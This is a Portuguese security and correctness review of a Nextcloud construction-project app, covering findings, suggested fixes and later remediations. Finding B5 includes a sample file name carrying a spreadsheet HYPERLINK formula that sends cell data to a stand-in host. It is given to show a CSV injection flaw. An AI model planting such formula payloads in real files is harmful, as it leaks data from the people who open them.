# Revisão N3 de fim de fase — Fase 1 (etapas 1.1 a 1.10)

Revisão somente leitura do branch `etapa/fase-1-fechamento` (igual a `main` mais o relatório consolidado
`docs/test-reports/fase-1.md`), em duas passadas, como manda o PLANO (§0.6):

- **(A) correção** (equivalente a `/code-review high`): `lib/` inteiro;
- **(B) segurança** (equivalente a `/security-review`): rotas, autorização, conta de serviço, obra sensível,
  máscara, UI (`src/`) e ADR-004.

O código foi confrontado com o Nextcloud 35.0.3 instalado na instância de dev (`/var/www/nextcloud`). Nada foi
executado contra a instância além de leitura. `php -l` passou em todos os arquivos de `lib/`. As revisões
anteriores (`review-1.10.md`, revisão da 1.9 em `docs/test-reports/1.9.md`, revisão da 1.7 em
`docs/test-reports/1.7.md`, autorrevisão da 1.3) não são repetidas aqui; a seção 4 confere se os achados delas
foram corrigidos.

## 1. Resumo executivo

Não há achado crítico nem alto. A fase está coerente entre as etapas: a migration é única e não foi alterada
depois da 1.1, as correções das revisões da 1.7, 1.9 e 1.10 estão no código, a autorização é feita antes de
qualquer leitura em todas as 17 rotas OCS, e a camada 1 (shares nativos) continua *fail-safe*. Os dois achados
**médios** são: (M1) a trava de exclusão protege só a conta de serviço e a lista `protected_accounts`, e **não**
a conta dona de uma obra legada, cuja exclusão apaga a obra inteira; (M2) na máscara das obras legadas, uma
regra mais restritiva numa subpasta é contornada renomeando ou excluindo uma pasta acima dela. Os demais
achados são baixos ou informativos. **Parecer: apto para a tag v0.1-alpha**, desde que: (1) M1 seja corrigido
ou aceito e documentado pelo usuário; (2) M2 seja corrigido ou documentado como limitação do modo legado
(transitório); (3) os pré-requisitos ainda abertos em `docs/test-reports/fase-1.md` §8 sejam cumpridos (aceite
de R-01/R-02 e do backup, `make appstore`, instalação limpa, guia do administrador em en).

| Severidade | Qtde | Achados |
|---|---|---|
| Crítico | 0 | — |
| Alto | 0 | — |
| Médio | 2 | M1, M2 |
| Baixo | 7 | B1 a B7 |
| Informativo | 7 | I1 a I7 |

## 2. Achados

### M1 — Médio: a conta dona de uma obra legada não é protegida contra exclusão (R-01)

- **Arquivos:** `lib/Service/ProtectedAccounts.php:178-181` (`isDeletionProtected` só considera `service_account`
  e `protected_accounts`), `lib/Listener/ProtectedAccountDeletionListener.php:281`,
  `lib/Service/LegacyService.php:114` (a obra legada grava `owner_uid` = conta comum).
- **Cenário:** uma obra é importada com `import-legacy <conta> Obras/OBR-X OBRX`. Meses depois, um administrador
  exclui essa conta (desligamento da pessoa). Nenhuma trava age: o `files_trashbin` apaga a lixeira e o core
  apaga a home dessa conta, com a obra legada inteira. O app só encerra as participações
  (`ProjectLifecycleListener`) e não avisa ninguém. O plano (1.10, tarefa 1) fala em travar "a conta dona", e o
  guia (`conta-dona.md` §7) não menciona obras legadas.
- **Correção sugerida:** em `isDeletionProtected`, considerar protegida também toda conta que é `owner_uid` de
  alguma obra (consulta em `bimcde_projects`, qualquer modo e status). Isso cobre também B2, porque o banco do
  app não é gravável pela interface web. Documentar no `conta-dona.md` e no guia de importação.

### M2 — Médio: regra restritiva em subpasta é contornada renomeando ou excluindo a pasta acima (máscara, modo legado)

- **Arquivos:** `lib/Storage/PermissionMaskWrapper.php:168-171` (`rmdir` confere só o próprio caminho),
  `:210-220` (`rename` confere UPDATE|DELETE só na origem), `lib/Service/PathRuleResolver.php:154-156` (só as
  pastas do template ou do mapa são estruturais), `lib/Storage/MaskPolicy.php:329`.
- **Cenário:** obra legada mascarada; regras `team:ELE ELE rwcd` (padrão da importação) e
  `team:ELE ELE/Projeto/Emitidos r` (pasta de emitidos travada). `ele1` renomeia `ELE/Projeto` para `ELE/X`: o
  wrapper exige UPDATE|DELETE em `ELE/Projeto`, que a regra de `ELE` dá. Depois disso, `ELE/X/Emitidos` não casa
  nenhuma regra restritiva e volta a ter `rwcd`. Excluir `ELE/Projeto` leva `Emitidos` junto para a lixeira do
  dono. As regras são por texto de caminho, e a operação na pasta-mãe não confere as regras dos descendentes.
  `docs/permissions.md` não descreve essa limitação.
- **Correção sugerida:** no `PathRuleResolver`, tratar como estrutural (sem UPDATE e sem DELETE) toda pasta que
  é **ancestral** do caminho de alguma regra cujas permissões não incluem UPDATE ou DELETE. A raiz e as pastas do
  mapa já são tratadas assim. Acrescentar o caso à matriz da 1.6 (`MaskTest`). Se o usuário preferir não
  corrigir, documentar em `permissions.md` e em `occ.md` que uma regra restritiva só vale enquanto as pastas
  acima dela também estiverem travadas.

### B1 — Baixo: sincronizações de grupo concorrentes podem devolver o acesso a uma participação encerrada

- **Arquivo:** `lib/Service/GroupSyncService.php:138-185` (sem trava por obra).
- **Cenário:** dois administradores da obra agem ao mesmo tempo: A adiciona um membro e B encerra a participação
  de X. A sincronização de A lê as participações antes do encerramento (X ainda está em `want`). A de B tira X do
  grupo. Depois disso, A lê a composição do grupo (X ausente) e o põe de volta. X mantém o acesso pelo share
  nativo até a próxima sincronização ou um `bimcde:repair`. Não há reparo periódico.
- **Correção sugerida:** serializar `sync()` por obra com `OCP\Lock\ILockingProvider` (ou `IMemcache::add`) e,
  dentro da trava, reler as participações; ou rodar o reparo da obra num job periódico.

### B2 — Baixo: as chaves de configuração da trava continuam graváveis pela API web de configuração de apps

- **Arquivos:** `lib/Service/ProtectedAccounts.php:165,179`, `lib/Service/ServiceAccount.php:38-40`.
- **Situação:** a correção do M1 da 1.10 assinou só a liberação (`unlock_grant`). O item 3 da sugestão (proteger
  `service_account` e `protected_accounts`) não foi feito. Confirmado no NC 35: `AppConfigController::setValue`
  (`apps/provisioning_api`) só recusa `installed_version`, `enabled` e `types`.
- **Cenário:** um administrador web grava `bimcde/service_account=outra` e `bimcde/protected_accounts=[]` e
  depois exclui `cde` pela tela de usuários. A trava não age. Tem o mesmo poder que desativar o app pela web
  (limitação documentada), mas o guia afirma que destravar "só pelo terminal" é a única via.
- **Correção sugerida:** a correção de M1 (proteger todo `owner_uid` de obra) fecha este caminho. Documentar em
  `conta-dona.md` §7.2 que um administrador web pode alterar a configuração do app.

### B3 — Baixo: participação gravada com o uid em outra caixa não concede acesso e não é encerrada

- **Arquivo:** `lib/Service/MemberService.php:128-136` (`userExists` não diferencia maiúsculas no backend
  `Database`, que compara `uid_lower`) e `:81` (grava o id como veio).
- **Cenário:** `POST /projects/{id}/members` com `principalId=ELE1` para a conta `ele1` (pela API ou pelo `occ`;
  a UI usa o autocomplete e manda o uid canônico). A participação é criada, mas
  `MemberMapper::findActiveForUser` compara `principal_id` com o uid canônico, então o usuário não tem papel. O
  `GroupSyncService` tenta incluir `ELE1`, e quem fica no grupo é `ele1`, que depois é removido por não estar em
  `want`. Na exclusão da conta, `ProjectLifecycleListener` não acha a participação e ela fica ativa.
- **Correção sugerida:** em `validatePrincipal`, trocar o id pelo `getUID()` de `IUserManager::get()` antes de
  gravar.

### B4 — Baixo: o administrador pode encerrar a última participação `admin` da obra

- **Arquivo:** `lib/Controller/ProjectApiController.php:268-284`, `lib/Service/MemberService.php:105-126`.
- **Cenário:** o único administrador encerra a própria participação, ou a do último outro admin. A obra fica sem
  ninguém que a administre pela UI. Só um administrador do servidor resolve, com `occ bimcde:member:add`. O mesmo
  estado acontece se `memberService->add` falhar logo depois de `projects->create` em
  `ProjectApiController.php:140-144` (pendência registrada na 1.5).
- **Correção sugerida:** recusar (409) o encerramento da última participação `admin` ativa direta. Na criação
  pela API, se a inclusão do criador falhar, registrar a obra como "sem administrador" na auditoria e avisar os
  administradores do servidor, ou desfazer a criação.

### B5 — Baixo: relatório CSV do `migrate-legacy` sem proteção contra injeção de fórmula

- **Arquivo:** `lib/Command/ProjectMigrateLegacy.php:57-60`.
- **Cenário:** quem edita a pasta legada cria um arquivo chamado `=HYPERLINK("https://exemplo.test/?"&A1;"x").txt`.
  O administrador abre `--report=migracao.csv` numa planilha, e a célula vira fórmula. A UI já neutraliza isso
  na exportação da auditoria (`src/services/csv.ts`), mas o comando não.
- **Correção sugerida:** aplicar ao CSV do comando a mesma regra de `csvField` (apóstrofo antes de `= + - @`,
  tab e CR no início).

### B6 — Baixo: `import-legacy` não confere de quem é a pasta nem a sobreposição com a base `CDE`

- **Arquivos:** `lib/Service/LegacyService.php:86-100`, `lib/Service/ProjectService.php:104-109`.
- **Cenários:**
  1. O administrador informa como dono uma conta que só **recebeu** a pasta por share. A importação aceita,
     porque o caminho existe na home dela. A máscara (`ProjectMountResolver`) procura obras pelo dono do share,
     que é outra conta. Com a máscara ligada, ela fica sem efeito (*fail-open* silencioso). O `access:check`
     mostra a diferença, mas só se alguém conferir.
  2. A checagem de sobreposição só compara obras do **mesmo** dono e por texto de caminho. Importar a pasta
     `CDE` da conta de serviço como legada é aceito quando ainda não há obra ISO. Uma obra ISO criada depois fica
     dentro da legada, e a máscara da legada passaria a valer nos shares da obra ISO, que também são da conta de
     serviço.
- **Correção sugerida:** recusar a importação quando `$root->getOwner()->getUID() !== $ownerUid` ou quando o
  storage é `ISharedStorage`. Recusar o dono igual à conta de serviço. Em `ProjectService::create`, recusar a
  criação se `CDE/<código>` ficar dentro da raiz de uma obra legada.

### B7 — Baixo: falha de leitura do hash interrompe a migração sem auditoria nem relatório

- **Arquivo:** `lib/Service/LegacyService.php:268` e `:309`, `:319`.
- **Cenário:** `File::hash()` devolve `false` quando o storage não consegue ler um arquivo (bloqueio, arquivo
  sumido entre a listagem e a leitura). Com `strict_types`, isso vira `TypeError` ao passar para `copyOne(string
  $hash)`. Toda a migração para, sem o `project.migrated` com as contagens e sem o CSV, embora as cópias
  anteriores já existam. A reexecução é idempotente (`identical`), então não há perda de dados.
- **Correção sugerida:** tratar o `hash` como `?string` e marcar o item como `failed`, seguindo para o próximo.

### I1 — Informativo: o ADR-004 afirma que as versões não são copiadas; isso não foi comprovado

- **Arquivo:** `lib/Service/LegacyService.php:315` (`$file->copy(...)`); `docs/adr/ADR-004-legado.md:47`.
- `Node::copy` dispara `NodeCopiedEvent`. O `files_versions` (`FileEventsListener::copy_hook` →
  `Storage::renameOrCopy(..., 'copy')`) copia os arquivos de versão quando origem e destino usam o mesmo backend
  de versões. Não deu para confirmar se isso acontece no `occ`, sem sessão. Os arquivos de versão em
  `cde/files_versions/.../01_COMPARTILHADO/` na instância de dev vêm do `putContent` do próprio teste, não da
  cópia. Se as versões forem copiadas, rascunhos anteriores da pasta legada ficam visíveis aos membros na área
  Compartilhado, o que contradiz "revisão 1" e o ADR.
- **Sugestão:** acrescentar ao `LegacyTest` um arquivo de origem com pelo menos uma versão e verificar o destino.
  Ou copiar por stream (`$parent->newFile($name, $file->fopen('rb'))`), que não dispara o hook de cópia de
  versões.

### I2 — Informativo: o simulador de acesso, em obra legada, percorre o disco para quem não é admin

- **Arquivo:** `lib/Service/AccessCheckService.php:129-131` e `:170-216`.
- A correção da 1.5 esconde `exists`/`isDir`, mas `legacyShares` segue a árvore real até o caminho pedido e lista
  os shares do dono nesses nós, com o destinatário. Como na obra legada os membros já veem a árvore da raiz, o
  risco prático é pequeno: revela destinatários de shares de subpastas. Sugestão: para quem não é admin da obra,
  parar o percurso no primeiro nó que o próprio usuário não enxerga.

### I3 — Informativo: pendência de índice já resolvida

`docs/test-reports/fase-1.md` §6, item 11, lista `members(principal_type, principal_id)` como pendente para a 7.1,
mas o índice `bimcde_mem_princ` já existe na migration (`Version000100Date20261210000000.php:86`). Fica pendente
só o índice único de `bimcde_acl_rules`.

### I4 — Informativo: recomendação do `admin_audit` (R-02) ausente do guia

O PLANO (R-02) lista a recomendação do app `admin_audit` como mitigação. Ela não aparece em
`docs/admin-guide/` nem no setup check.

### I5 — Informativo: resíduos dos testes na conta de serviço da instância de dev

A lixeira da conta de serviço tem cerca de 775 itens (cerca de 117 MB) e há arquivos de versão de obras de teste
já removidas. Isso não afeta o código, mas deixa a listagem da lixeira da obra (que lê a lixeira inteira, M2 da
1.10) mais lenta nos testes e polui a instância. Sugestão: o `tearDown` das suítes server deve limpar também a
lixeira e as versões que criou, ou rodar `occ trashbin:cleanup cde` na instância **descartável**.

### I6 — Informativo: grupo comum como principal dá papel a quem administra esse grupo

`MemberService` aceita qualquer grupo do Nextcloud como principal. Quem pode alterar a composição desse grupo (um
subadministrador do grupo) passa a conceder papéis na obra, inclusive `admin`. É o comportamento previsto, mas
vale citar no guia do administrador (papéis).

### I7 — Informativo: limitações aceitas que continuam valendo

Continuam corretas: o *fail-open* da máscara com o app desativado (R-11, aceito); a destrava que não resiste à
desativação do app pela web (documentada); a cópia do core na lixeira pessoal de quem excluiu (decisão pendente
da 1.10); o escopo da lixeira por caminho textual (B3 da 1.10, aceito); e a listagem do `project:sensitive`, que
não cobre Teams, Talk, Deck e links em pastas ancestrais (1.9).

## 3. Verificado e correto

**Passada A — correção**

- Migration única (`Version000100…`), alterada só no commit da 1.1; nomes ≤ 27, sem FK, `NOT NULL` sem default vazio (regras do Oracle).
- Índices únicos de `projects.code` e `teams(project_id, code)` cobrem as corridas de criação de obra e equipe (CONFLICT, sem efeito parcial).
- `ProjectService::create`: conflitos checados antes de qualquer efeito; compensação em ordem inversa; pasta só é apagada se vazia; auditoria `project.create_failed` sem id de obra.
- `Compensation::isRollingBack` impede o reparo de reagir aos grupos que a própria compensação apaga.
- `GroupSyncService` lê a composição pelo backend (`searchUsers('')`) e recalcula do zero; a conta de serviço fica em todos os grupos gerenciados.
- `RepairService` nunca apaga; não recria a raiz da obra; obras legadas ignoradas; dry-run sem efeito.
- Listener de grupo excluído com prioridade -100, depois de o core apagar os shares (correção alta da 1.9 presente).
- `LegacyService::import` em transação; `..` recusado; mapa validado (existência, código, duplicidade, sobreposição); `legacy_map` com chaves numéricas tratado com `strval`.
- `LegacyService::migrate`: origem nunca movida; sha256 da origem antes e depois da cópia e do destino; cópia divergente apagada (vai para a lixeira); `identical`/`conflict` sem sobrescrever; saída 1 em conflito ou falha.
- `PathRuleResolver`: prefixo mais longo, OR dos sujeitos, READ sempre mantido, estruturais sem UPDATE/DELETE, `..` e byte nulo recusados, NFC.
- `MaskPolicy` é *fail-closed* (READ) em erro de cálculo ou caminho inválido; SHARE sempre retirado; ancestrais da obra dentro do share só `READ|CREATE`.
- `PermissionMaskWrapper`: as permissões expostas e as operações de escrita concordam; `moveFromStorage` do `Local` confere `isDeletable` no storage de origem já embrulhado.
- `MaskedCache` não grava permissões no filecache (não contamina o dono).
- `ProjectMountResolver` não guarda cache entre requisições; obra encerrada fica só leitura.
- `ProjectTrashService`: B1 (`getNonExistingName`), B2 (status revalidado no job), B4 (papel antes do modo) e I5 (`.`/`..`) da 1.10 corrigidos.
- Auditoria somente inserção (`AuditEntryMapper` recusa `update`/`delete`).
- `php -l` sem erros em `lib/`.

**Passada B — segurança**

- As 17 rotas OCS (`ProjectApiController`, `TrashApiController`, `FileApiController`) exigem login, têm `#[NoAdminRequired]` e não têm `PublicPage`, `NoCSRFRequired` nem `CORS`; a única rota com `NoCSRFRequired` é a página HTML (GET sem efeito).
- Autorização antes de qualquer leitura; obra inexistente e obra alheia dão o mesmo 403.
- IDOR: `endMember` confere a obra da participação; `teamId` precisa ser da obra; a lixeira resolve o item pelo par `trashName` + `fileId` no servidor; `files/{fileId}/context` resolve o id na home do próprio usuário.
- Escalonamento: só `admin` da obra altera participações e regras; administrador do Nextcloud não ganha papel; grupos `bimcde-*` e a conta de serviço não podem ser principais.
- Injeção: consultas pelo QueryBuilder com parâmetros nomeados; template escolhido de uma lista fixa (sem caminho vindo do cliente); códigos de obra e equipe ASCII restritos.
- Path traversal: `normalize` recusa `..` no simulador, nas regras, na importação e na lixeira; caminho de regra sem caracteres de controle ou de formatação e com até 1024 bytes.
- Vazamento entre obras: DTOs sem caminhos da conta de serviço, ids de arquivo ou grupos; simulador esconde `exists`/`isDir` de quem não é admin (ver I2 para o modo legado).
- Conta de serviço: login bloqueado antes da senha (sem oráculo), sessão encerrada depois do login (SSO), tokens revogados a cada hora, impressão digital da senha no setup check, conta sempre ativa.
- Trava de exclusão: prioridade 1000, exceção fora do `safely()`, liberação assinada com HMAC do `secret` (M1 da 1.10 corrigido) e gasta em qualquer tentativa.
- Obra sensível: `RestrictInteractionEvent` com lista de permitidos (só usuário e grupo internos); *fail-closed*; link direto (`BeforeDirectFileDownloadEvent`, disparado só pelo `DirectController`) recusado.
- Limite de requisições na lixeira (30/min e 20/min); restauração só no CLI, com a sessão devolvida no `finally`.
- UI: nenhum `v-html`; interpolação `{{ }}`; `t()` escapa os parâmetros; `showSuccess` em texto; CSP padrão do Nextcloud (o app não a afrouxa); chamadas com `OCS-APIRequest` e token CSRF do `@nextcloud/axios`; exportação CSV da auditoria neutraliza fórmulas.
- **ADR-004:** a implementação cumpre o ADR. `import-legacy` não cria pastas, grupos nem shares; as equipes vêm do mapa ou das subpastas com código válido; a regra `team:<id>` vem com permissão de trabalho; o mapa fica em `settings.legacy_map`; todas as recusas listadas existem (com a ressalva de B6 sobre dono e sobreposição); grava em transação e audita `project.imported`; GroupSync e reparo ignoram a obra legada. `migrate-legacy` exige a obra ISO de destino com todas as equipes, simula por padrão, copia para `Obra/<compartilhado>/<EQUIPE>/<sub>`, confere o sha256, é idempotente, lista `unmapped` e grava o CSV com `state`/`revision` e a auditoria nas duas obras. Consequências: continuam válidas (legado intacto e editável; espaço dobrado, possivelmente mais se as versões forem copiadas, ver I1; pastas fora das equipes exigem mapa). A frase "versões não são copiadas" não está comprovada (I1).
- **R-01:** mitigado como o plano descreve para a conta de serviço (trava real nas três vias, destrava em duas etapas pelo terminal, setup checks de backend, retenção, User retention e backup). Lacunas: M1 (dono de obra legada) e B2 (configuração gravável pela web). As rotas não bloqueáveis estão documentadas.
- **R-02:** mitigado no que cabe à fase 1 (login bloqueado, tokens revogados, alerta de troca de senha e de login posterior). A integridade (5.11) e o encadeamento da auditoria (5.10) são de fases futuras. A recomendação do `admin_audit` falta no guia (I4).
- **R-11:** mitigado como descrito. A máscara só existe no modo legado, é ligada por obra e é *fail-closed* em erro de cálculo. O guia (`occ.md`, `runbook.md`, `conta-dona.md`) manda atualizar o app antes do Nextcloud e migrar. `max-version=35` faz o *fail-open* acontecer exatamente no cenário aceito no ADR-001.

## 4. Achados anteriores: situação

| Origem | Achado | Situação no código |
|---|---|---|
| 1.7 | Injeção de fórmula via `;` no CSV da auditoria | Corrigido (`src/services/csv.ts`) |
| 1.7 | Caminho de regra com U+202E ou longo | Corrigido (`AclService::normalize`) |
| 1.7 | Regra alterada em obra ISO ou encerrada | Corrigido (`assertLegacy`) |
| 1.7 | `project_creators` com tipo errado | Corrigido (`ProjectCreators::canCreate`) |
| 1.9 | Reparo de grupo antes de o core apagar os shares (alto) | Corrigido (prioridade -100) |
| 1.9 | Lista de permitidos, link direto, falha por obra, uid canônico, tipo errado de configuração | Corrigidos |
| 1.10 | M1 destrava forjável | Corrigido para a liberação; as chaves `service_account`/`protected_accounts` seguem graváveis (B2) |
| 1.10 | M2 listagem lê a lixeira inteira | Mitigado com limite de requisições; consulta paginada no banco pendente (decisão) |
| 1.10 | B1, B2, B4, I5 | Corrigidos |
| 1.10 | B3 escopo por caminho textual | Aceito e documentado |
| 1.5 | Obra sem admin se a inclusão do criador falhar | Não tratado (B4) |

## 5. Decisões que cabem ao usuário

1. **M1:** proteger contra exclusão toda conta dona de obra (inclusive legada)? Recomendação: sim. A mudança é
   pequena e fecha também B2.
2. **M2:** corrigir a máscara (ancestrais de regras restritivas viram estruturais) antes da v0.1-alpha, ou
   documentar como limitação do modo legado transitório?
3. **B4:** impedir o encerramento do último `admin` da obra? Na criação pela API com falha ao incluir o criador,
   desfazer a obra ou só alertar?
4. **B1:** aceitar a janela de corrida até haver reparo periódico, ou serializar a sincronização por obra já?
5. **I1:** se as versões forem copiadas na migração, mantê-las (histórico) ou garantir só o conteúdo atual, como
   diz o ADR-004? Em qualquer caso, corrigir o ADR ou o código para que digam a mesma coisa.
6. **I5:** autorizar a limpeza da lixeira e das versões da conta de serviço na instância **descartável** (nunca
   excluir nem desativar a conta).
7. Pendências já listadas em `docs/test-reports/fase-1.md` §6 e §8 (aceite de R-01, R-02 e R-11, backup,
   teste destrutivo em instância descartável, ADR-004 aceito pelo usuário) continuam valendo.

---

## 6. Tratamento dos achados (agente principal, 2026-12-05)

| Achado | Situação |
|---|---|
| M1 dono de obra legada sem proteção | **Corrigido**: `ProtectedAccounts::isDeletionProtected` passa a incluir todo `owner_uid` de obra (consulta falha → recusa a exclusão). Teste em `AccountDeletionLockTest::testOwnerOfAProjectIsProtectedFromDeletion`. O dono de obra legada já se exclui só com a destrava em 2 etapas. |
| M2 regra restritiva contornada ao renomear pasta acima | **Corrigido** (decisão do usuário: seguir a recomendação). `PathRuleResolver` marca como estruturais todos os ancestrais de regras que não concedem alterar/criar/excluir. Testes: `PathRuleResolverTest::testFoldersAboveARestrictiveRuleAreStructural` e `MaskTest::testRestrictiveRuleCannotBeEscapedByRenamingTheParent` (22 testes, 212 asserções no `MaskTest`). |
| B2 chaves graváveis pela API web | **Aceito** (mesma limitação de desativar o app pela web); a liberação da destrava continua assinada. Fica a recomendação de o setup check acusar alteração dessas chaves, para a 7.2. |
| B5 CSV com fórmulas | **Corrigido** (`ProjectMigrateLegacy::csvSafe`, teste unitário). |
| I3 índice pendente | Já existe na migration; removido das pendências. |
| B1, B3, B4, B6, B7, I1, I2, I4, I5, I6, I7 | **Adiados**, registrados em `docs/test-reports/fase-1.md` §6 para a fase 7 (ou antes, se o usuário pedir). I1: testar a cópia de versões na migração do legado antes de afirmar o contrário no ADR-004. I5: resíduos de teste só afetam a instância de dev. |
